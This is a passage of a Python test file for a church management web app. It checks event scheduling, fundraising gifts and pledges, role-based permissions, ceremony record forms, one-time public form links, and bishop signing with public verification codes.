    assert same.status_code == 409 and same.json["clashes"][0]["title"] == "Prayer day"
    assert client.post("/api/events", json={"title": "Choir practice", "starts_on": "2027-05-10", "confirm": True}, headers=kor).status_code == 201
    other = client.post("/api/events", json={"title": "Women's day", "starts_on": "2027-05-02"}, headers=hq)
    assert other.status_code == 201
    assert client.post("/api/events", json={"title": "Men's day", "starts_on": "2027-05-02"}, headers=kor).status_code == 201
    assert client.post("/api/events", json={"title": "x", "starts_on": "2027-05-02"}, headers=kor).json["field"] == "title"
    assert client.post("/api/events", json={"title": "Bad", "starts_on": "2027-05-03", "ends_on": "2027-05-01"}, headers=kor).json["field"] == "ends_on"
    assert client.put(f"/api/events/{other.json['id']}", json={"title": "Women's day", "starts_on": "2027-05-03"}, headers=kor).status_code == 403
    assert client.delete(f"/api/events/{made.json['id']}", headers=kor).status_code == 403
    assert client.put(f"/api/events/{made.json['id']}", json={**passover, "starts_on": "2027-04-21", "confirm": True}, headers=hq).json["starts_on"] == "2027-04-21"
    seen = lambda h, **q: sorted(e["title"] for e in client.get("/api/events", query_string=q, headers=h).json)
    assert seen(bishop) == ["Choir practice", "Men's day", "Passover Convention", "Prayer day", "Women's day", "Youth Service"]
    assert seen(bishop, branch_id=1) == ["Passover Convention", "Women's day"]
    assert seen(pastor2) == ["Choir practice", "Men's day", "Passover Convention", "Prayer day", "Youth Service"]
    assert seen(cell) == ["Passover Convention", "Women's day"]
    assert seen(cell, **{"from": "2027-05-01", "to": "2027-05-31"}) == ["Women's day"]
    assert client.post("/api/events", json={"title": "Nope", "starts_on": "2027-06-01"}, headers=bishop).status_code == 403
    assert client.delete(f"/api/events/{other.json['id']}", headers=hq).status_code == 200
    assert ChurchEvent.query.count() == 5


def test_main_events_crusades_and_event_money(client):
    k = User(email="sec2@t", name="Korrompoi Secretary", role="secretary", branch_id=2)
    k.set_password("password-123")
    db.session.add(k)
    db.session.commit()
    hq, kor, bishop, pastor2, cell = login(client, "sec@t"), login(client, "sec2@t"), login(client, "bishop@t"), login(client, "pastor2@t"), login(client, "cell@t")
    passover = {"title": "Passover Convention", "starts_on": "2027-04-22", "ends_on": "2027-04-25", "kind": "main", "target": 1000000}
    assert client.post("/api/events", json=passover, headers=kor).status_code == 403
    main = client.post("/api/events", json=passover, headers=hq).json
    assert main["kind"] == "main" and main["all_branches"] and main["target"] == 1000000
    crusade = client.post("/api/events", json={"title": "Korrompoi Crusade", "starts_on": "2027-03-05", "ends_on": "2027-03-07", "kind": "crusade", "target": 150000}, headers=kor).json
    other = client.post("/api/events", json={"title": "HQ Crusade", "starts_on": "2027-03-07", "kind": "crusade"}, headers=hq)
    assert other.status_code == 409 and "has Korrompoi Crusade on Fri 5 Mar 2027" in other.json["message"] and "one crusade at a time" in other.json["message"]
    assert client.post("/api/events", json={"title": "HQ Crusade", "starts_on": "2027-03-07", "kind": "crusade", "confirm": True}, headers=hq).status_code == 409
    assert client.post("/api/events", json={"title": "Prayer day", "starts_on": "2027-03-07"}, headers=hq).status_code == 201
    assert client.post("/api/events", json={"title": "Bad", "starts_on": "2027-03-20", "kind": "party"}, headers=hq).json["field"] == "kind"
    assert "Korrompoi Crusade" in [e["title"] for e in client.get("/api/events", headers=cell).json]
    gift = {"amount": 200000, "method": "cash", "date": "2027-01-10", "contributor": "Women's Fellowship"}
    assert client.post(f"/api/events/{main['id']}/gifts", json=gift, headers=hq).status_code == 201
    assert client.post(f"/api/events/{main['id']}/gifts", json={**gift, "amount": 5000, "method": "mpesa", "reference": "UJK4H7X2PQ"}, headers=kor).status_code == 201
    assert client.post(f"/api/events/{main['id']}/gifts", json={**gift, "method": "mpesa", "reference": "UJK4H7X2PQ"}, headers=hq).status_code == 409
    assert client.post(f"/api/events/{main['id']}/pledges", json={"member_id": 3, "amount": 400000, "due_date": "2027-04-01"}, headers=hq).json["field"] == "member_id"
    pl = client.post(f"/api/events/{main['id']}/pledges", json={"member_id": 1, "amount": 400000, "due_date": "2027-04-01"}, headers=hq).json
    assert pl["project"] == "Passover Convention"
    assert client.post(f"/api/pledges/{pl['id']}/payments", json={"amount": 100000, "method": "cash"}, headers=hq).status_code == 201
    client.post(f"/api/events/{main['id']}/pledges", json={"member_id": 3, "amount": 20000, "due_date": "2027-04-01"}, headers=kor)
    for who in (pastor2, bishop, cell):
        assert client.post(f"/api/events/{main['id']}/gifts", json=gift, headers=who).status_code == 403
    g = client.get(f"/api/events/{main['id']}/giving", headers=bishop).json
    assert (g["target"], g["gifts_total"], g["pledged"], g["pledge_paid"], g["raised"], g["owed"], g["remaining"]) == (1000000, 205000, 420000, 100000, 305000, 320000, 695000)
    assert len(g["pledges"]) == 2 and len(g["gifts"]) == 2 and [b["branch_id"] for b in g["by_branch"]] == [1, 2]
    g2 = client.get(f"/api/events/{main['id']}/giving", headers=pastor2).json
    assert g2["raised"] == 305000 and [p["member_name"] for p in g2["pledges"]] == ["Peter Sankale"] and len(g2["gifts"]) == 1 and not g2["can_record"]
    assert client.get(f"/api/events/{main['id']}/giving", headers=cell).status_code == 403
    hq_only = client.post("/api/events", json={"title": "HQ Retreat", "starts_on": "2027-06-01", "target": 50000}, headers=hq).json
    assert client.get(f"/api/events/{hq_only['id']}/giving", headers=pastor2).status_code == 404
    assert client.post(f"/api/events/{hq_only['id']}/gifts", json=gift, headers=kor).status_code == 404
    fund = client.get("/api/building-fund", headers=bishop).json
    assert fund["pledged_total"] < 420000 and fund["direct_total"] < 205000
    assert client.delete(f"/api/events/{main['id']}", headers=hq).status_code == 409
    assert client.delete(f"/api/events/{hq_only['id']}", headers=hq).status_code == 200


def test_event_dates_to_be_confirmed_and_speakers(client):
    hq, bishop = login(client, "sec@t"), login(client, "bishop@t")
    passover = {"title": "Passover Convention", "starts_on": "2027-04-15", "kind": "main", "date_tbc": True, "target": 1000000, "led_by": "Bishop", "speakers": "Guest speaker from Nairobi"}
    made = client.post("/api/events", json=passover, headers=hq).json
    assert (made["starts_on"], made["ends_on"], made["date_tbc"], made["led_by"]) == ("2027-04-01", "2027-04-01", True, "Bishop")
    assert client.post("/api/events", json={"title": "Prayer day", "starts_on": "2027-04-01"}, headers=hq).status_code == 201
    fixed = client.put(f"/api/events/{made['id']}", json={**passover, "date_tbc": False, "starts_on": "2027-04-22", "ends_on": "2027-04-25", "confirm": True}, headers=hq).json
    assert (fixed["starts_on"], fixed["date_tbc"]) == ("2027-04-22", False)
    assert client.post(f"/api/events/{made['id']}/gifts", json={"amount": 1000, "method": "cash", "date": "2027-01-10", "contributor": "x"}, headers=hq).status_code == 201
    assert client.get(f"/api/events/{made['id']}/giving", headers=bishop).json["raised"] == 1000


def test_forms_records_and_one_time_links(client):
    hq, bishop, pastor2, cell = login(client, "sec@t"), login(client, "bishop@t"), login(client, "pastor2@t"), login(client, "cell@t")
    specs = client.get("/api/forms/specs", headers=hq).json
    assert set(specs) == {"dedication", "baptism", "marriage", "new_member", "new_believer", "transfer", "visitor"}
    assert client.get("/api/forms/specs", headers=cell).status_code == 403
    child = {"kind": "dedication", "name": "Baby Grace Wanjiru", "birth_date": "2026-10-02", "gender": "F", "father_name": "John Kamau", "father_phone": "0712 345678", "father_member": "LAIM HQ", "mother_name": "Mary Wanjiru", "ceremony_date": "2026-12-27", "minister": "Bishop"}
    made = client.post("/api/ceremonies", json=child, headers=hq)
    assert made.status_code == 201 and made.json["status"] == "waiting" and made.json["answers"]["father_name"] == "John Kamau"
    for bad, field in (({"father_name": "", "mother_name": ""}, "father_name"), ({"father_phone": "abc"}, "father_phone"), ({"birth_date": "2099-01-01"}, "birth_date"), ({"gender": "X"}, "gender"), ({"father_member": "Nairobi"}, "father_member"), ({"name": ""}, "name")):
        assert client.post("/api/ceremonies", json={**child, **bad}, headers=hq).json["field"] == field, field
    assert client.post("/api/ceremonies", json={"kind": "party"}, headers=hq).json["field"] == "kind"
    member = {"kind": "new_member", "first_name": "Ann", "surname": "Mumbi", "gender": "F", "phone": "0722 000111", "serve_in": ["Worship", "Hacking"], "single_parent": True}
    assert client.post("/api/ceremonies", json=member, headers=hq).json["field"] == "consent"
    m = client.post("/api/ceremonies", json={**member, "consent": True, "email": "ann@example.com"}, headers=hq).json
    assert m["name"] == "Ann Mumbi" and m["answers"]["serve_in"] == ["Worship"] and m["answers"]["single_parent"] is True and m["status"] == "waiting"
    assert client.post("/api/ceremonies", json={**member, "consent": True, "email": "nope"}, headers=hq).json["field"] == "email"
    wed = {"kind": "marriage", "groom_name": "Paul Otieno", "groom_phone": "0711 111111", "bride_name": "Faith Akinyi", "bride_phone": "0722 222222", "expected_guests": "200", "groom_status": ["Born again"]}
    w = client.post("/api/ceremonies", json=wed, headers=hq).json
    assert w["name"] == "Paul Otieno & Faith Akinyi" and w["phone"] == "0711 111111"
    assert client.post("/api/ceremonies", json={**wed, "expected_guests": "lots"}, headers=hq).json["field"] == "expected_guests"
    for who in (pastor2, bishop, cell):
        assert client.post("/api/ceremonies", json=child, headers=who).status_code == 403
    assert client.get("/api/ceremonies", headers=cell).status_code == 403
    assert client.post("/api/form-links", json={"kind": "marriage", "days": 99}, headers=hq).json["field"] == "days"
    one = client.post("/api/form-links", json={"kind": "marriage", "days": 7, "label": "Paul and Faith"}, headers=hq).json
    assert one["single_use"] and one["live"] and one["label"] == "Paul and Faith"
    pub = client.get(f"/api/public/forms/{one['token']}").json
    assert pub["spec"]["kind"] == "marriage" and "office" not in pub["spec"] and pub["single_use"]
    sneaky = {**{k: v for k, v in wed.items() if k != "kind"}, "kind": "dedication", "counselling": "fake", "ceremony_date": "2026-01-01", "approved_by": "me"}
    assert client.post(f"/api/public/forms/{one['token']}", json=sneaky).status_code == 201
    again = client.get(f"/api/public/forms/{one['token']}")
    assert again.status_code == 410 and "already been sent" in again.json["message"]
    assert client.post(f"/api/public/forms/{one['token']}", json=sneaky).status_code == 410
    rec = next(r for r in client.get("/api/ceremonies?kind=marriage", headers=hq).json if r["status"] == "new")
    assert rec["kind"] == "marriage" and rec["answers"].get("counselling", "") == "" and rec["answers"]["approved_by"] == "" and rec["answers"]["ceremony_date"] == ""
    assert client.get("/api/form-links", headers=hq).json[0]["state"] == "used"
    open_link = client.post("/api/form-links", json={"kind": "visitor", "days": 1, "single_use": False}, headers=hq).json
    for n in range(3):
        assert client.post(f"/api/public/forms/{open_link['token']}", json={"name": f"Visitor {n}", "would_like": ["Prayer"]}).status_code == 201
    assert client.post(f"/api/public/forms/{open_link['token']}", json={"name": "Spam", "website": "x"}).status_code == 201
    visitors = client.get("/api/ceremonies?kind=visitor", headers=hq).json
    assert sorted(v["name"] for v in visitors) == ["Visitor 0", "Visitor 1", "Visitor 2"]
    counts = client.get("/api/ceremonies/counts", headers=bishop).json
    assert counts["visitor"] == {"new": 3, "waiting": 0, "total": 3} and counts["marriage"]["new"] == 1
    ok = client.put(f"/api/ceremonies/{rec['id']}", json={**rec["answers"], "approved_by": "Pastor", "counselling": "3 sessions"}, headers=hq).json
    assert ok["status"] == "waiting" and ok["answers"]["counselling"] == "3 sessions"
    assert client.get(f"/api/ceremonies/{rec['id']}", headers=bishop).status_code == 200
    assert client.get(f"/api/ceremonies/{rec['id']}", headers=pastor2).status_code == 404
    assert client.get("/api/ceremonies", headers=pastor2).json == []
    assert client.post(f"/api/form-links/{open_link['id']}/stop", headers=hq).json["state"] == "stopped"
    assert client.get(f"/api/public/forms/{open_link['token']}").status_code == 404
    assert client.get("/api/public/forms/not-a-real-token").status_code == 404
    assert client.delete(f"/api/ceremonies/{rec['id']}", headers=hq).status_code == 200


def test_bishop_signs_records_and_already_done_links(client):
    hq, bishop, pastor2 = login(client, "sec@t"), login(client, "bishop@t"), login(client, "pastor2@t")
    done = client.post("/api/form-links", json={"kind": "dedication", "days": 3, "already_done": True, "label": "Joseph"}, headers=hq).json
    assert done["already_done"]
    spec = client.get(f"/api/public/forms/{done['token']}").json["spec"]
    titles = [g["title"] for g in spec["groups"]]
    assert "The dedication" in titles and "Dedication" not in titles and spec["already_done"]
    child = {"name": "Joseph Mwangi", "father_name": "Peter Mwangi", "father_phone": "0712 345678"}
    assert client.post(f"/api/public/forms/{done['token']}", json=child).json["field"] == "done_date"
    assert client.post(f"/api/public/forms/{done['token']}", json={**child, "done_date": "2099-01-01"}).json["field"] == "done_date"
    assert client.post(f"/api/public/forms/{done['token']}", json={**child, "done_date": "2021-03-14", "done_place": "LAIM HQ", "done_minister": "Bishop"}).status_code == 201
    rec = client.get("/api/ceremonies?kind=dedication", headers=hq).json[0]
    assert (rec["status"], rec["answers"]["ceremony_date"], rec["answers"]["minister"], rec["answers"]["place"]) == ("new", "2021-03-14", "Bishop", "LAIM HQ")
    assert client.post(f"/api/ceremonies/{rec['id']}/sign", headers=bishop).json["message"].startswith("The branch secretary")
    ok = client.put(f"/api/ceremonies/{rec['id']}", json={**rec["answers"], "approved_by": "HQ Secretary"}, headers=hq).json
    assert ok["status"] == "waiting" and client.get("/api/ceremonies/counts", headers=bishop).json["dedication"]["waiting"] == 1
    assert client.post(f"/api/ceremonies/{rec['id']}/sign", headers=hq).status_code == 403
    assert client.post(f"/api/ceremonies/{rec['id']}/sign", headers=bishop).json["message"].startswith("Save your signature")
    assert client.put("/api/me/signature", json={"signature": "hello"}, headers=bishop).status_code == 422
    assert client.put("/api/me/signature", json={"signature": "data:image/png;base64,AAAA"}, headers=hq).status_code == 403
    sig = "data:image/png;base64," + "A" * 500
    assert client.put("/api/me/signature", json={"signature": sig}, headers=bishop).json["signature"] == sig
    signed = client.post(f"/api/ceremonies/{rec['id']}/sign", headers=bishop).json
    assert signed["status"] == "official" and signed["signed_by"] == "bishop@t" and len(signed["sign_code"]) == 9
    assert client.post(f"/api/ceremonies/{rec['id']}/sign", headers=bishop).status_code == 409
    full = client.get(f"/api/ceremonies/{rec['id']}", headers=hq).json
    assert full["signature"] == sig
    v = client.get(f"/api/public/verify/{signed['sign_code'].lower()}").json
    assert (v["name"], v["signed_by"], v["ceremony_date"]) == ("Joseph Mwangi", "bishop@t", "2021-03-14") and "answers" not in v
    assert client.get("/api/public/verify/0000-0000").status_code == 404
    edited = client.put(f"/api/ceremonies/{rec['id']}", json={**full["answers"], "notes": "fixed spelling"}, headers=hq).json
    assert edited["status"] == "waiting" and edited["sign_code"] == ""
    assert client.get(f"/api/public/verify/{signed['sign_code']}").status_code == 404
    visitor_link = client.post("/api/form-links", json={"kind": "visitor", "days": 1, "already_done": True}, headers=hq).json
    assert visitor_link["already_done"] is False
    v2 = client.post("/api/ceremonies", json={"kind": "visitor", "name": "Guest"}, headers=hq).json
    assert v2["status"] == "official"
    assert client.post(f"/api/ceremonies/{v2['id']}/sign", headers=bishop).status_code == 422


def test_event_cash_and_pledges_can_be_corrected(client):
    hq, kor_pastor, bishop = login(client, "sec@t"), login(client, "pastor2@t"), login(client, "bishop@t")
    ev = client.post("/api/events", json={"title": "Passover Convention", "starts_on": "2027-04-01", "date_tbc": True, "kind": "main", "target": 1000000}, headers=hq).json
    funds = client.get("/api/funds", headers=kor_pastor).json
    assert [f["title"] for f in funds] == ["Passover Convention"]
    cash = client.post(f"/api/events/{ev['id']}/gifts", json={"amount": 200000, "method": "cash", "date": "2027-01-04"}, headers=hq).json
    assert cash["contributor"] == "Cash"
    mp = client.post(f"/api/events/{ev['id']}/gifts", json={"amount": 5000, "method": "mpesa", "reference": "UJK4H7X2PQ", "date": "2027-01-04", "contributor": "Well-wisher"}, headers=hq).json
    pl = client.post(f"/api/events/{ev['id']}/pledges", json={"member_id": 1, "amount": 300000, "due_date": "2027-03-31"}, headers=hq).json
    g = client.get(f"/api/events/{ev['id']}/giving", headers=bishop).json
    assert (g["raised"], g["pledged"], g["remaining"]) == (205000, 300000, 795000)
    paid = client.post(f"/api/pledges/{pl['id']}/payments", json={"amount": 50000, "method": "cash"}, headers=hq).json
    assert client.get(f"/api/events/{ev['id']}/giving", headers=bishop).json["raised"] == 255000
    assert client.put(f"/api/events/{ev['id']}/gifts/{cash['id']}", json={"amount": 270000, "method": "cash", "date": "2027-01-11", "contributor": "Counted cash"}, headers=hq).json["amount"] == 270000
    assert client.put(f"/api/events/{ev['id']}/gifts/{cash['id']}", json={"amount": 1, "method": "cash", "date": "2027-01-11"}, headers=kor_pastor).status_code == 403
    assert client.put(f"/api/events/{ev['id']}/gifts/{mp['id']}", json={"amount": 5000, "method": "mpesa", "reference": "NEWCODE123", "date": "2027-01-04"}, headers=hq).json["reference"] == "NEWCODE123"
    assert client.post(f"/api/events/{ev['id']}/gifts", json={"amount": 10, "method": "mpesa", "reference": "UJK4H7X2PQ", "date": "2027-01-04"}, headers=hq).status_code == 201
    assert client.put(f"/api/pledges/{pl['id']}", json={"amount": 40000, "due_date": "2027-03-31"}, headers=hq).json["field"] == "amount"
    assert client.put(f"/api/pledges/{pl['id']}", json={"amount": 350000, "due_date": "2027-03-31"}, headers=hq).json["amount"] == 350000
    pay_id = paid["payments"][0]["id"]
    assert client.delete(f"/api/pledges/{pl['id']}/payments/{pay_id}", headers=hq).json["paid"] == 0
    assert [p["project"] for p in client.get(f"/api/pledges?fund={ev['id']}", headers=hq).json] == ["Passover Convention"]
    assert all(p["event_id"] is None for p in client.get("/api/pledges?fund=building", headers=hq).json)
    assert client.delete(f"/api/events/{ev['id']}/gifts/{mp['id']}", headers=hq).status_code == 200
    assert client.post(f"/api/events/{ev['id']}/gifts", json={"amount": 10, "method": "mpesa", "reference": "NEWCODE123", "date": "2027-01-04"}, headers=hq).status_code == 201
    assert client.delete(f"/api/pledges/{pl['id']}", headers=kor_pastor).status_code == 403
    assert client.delete(f"/api/pledges/{pl['id']}", headers=hq).status_code == 200
    g = client.get(f"/api/events/{ev['id']}/giving", headers=bishop).json
    assert (g["raised"], g["pledged"]) == (270020, 0)


def test_already_done_records_from_link_and_paper(client):
    hq, bishop = login(client, "sec@t"), login(client, "bishop@t")
    specs = client.get("/api/forms/specs", headers=hq).json
    assert specs["dedication"]["done_title"] == "Child dedication record" and "Dedication" not in [g["title"] for g in specs["dedication"]["done_groups"]]
    assert "done_title" not in specs["visitor"]
    link = client.post("/api/form-links", json={"kind": "baptism", "days": 3, "already_done": True}, headers=hq).json
    assert client.get(f"/api/public/forms/{link['token']}").json["spec"]["title"] == "Water baptism record"
    assert client.post(f"/api/public/forms/{link['token']}", json={"name": "Mary Atieno", "phone": "0712 000999", "done_date": "2015-08-09"}).status_code == 201
    rec = client.get("/api/ceremonies?kind=baptism", headers=hq).json[0]
    assert rec["already_done"] is True
    ok = client.put(f"/api/ceremonies/{rec['id']}", json={**rec["answers"], "ceremony_date": ""}, headers=hq).json
    assert ok["field"] == "ceremony_date"
    child = {"kind": "dedication", "already_done": True, "name": "Joy Wanjiru", "father_name": "James", "father_phone": "0712 345678", "place": "LAIM HQ", "minister": "Bishop"}
    assert client.post("/api/ceremonies", json=child, headers=hq).json["field"] == "ceremony_date"
    made = client.post("/api/ceremonies", json={**child, "ceremony_date": "2026-12-27"}, headers=hq).json
    assert made["already_done"] is True and made["status"] == "waiting"
    plain = client.post("/api/ceremonies", json={"kind": "dedication", "name": "Baby Two", "father_name": "Peter", "father_phone": "0712 345678"}, headers=hq).json
    assert plain.get("already_done") is False, plain
    v = client.post("/api/ceremonies", json={"kind": "visitor", "name": "Guest", "already_done": True}, headers=hq).json
    assert v.get("already_done") is False, v
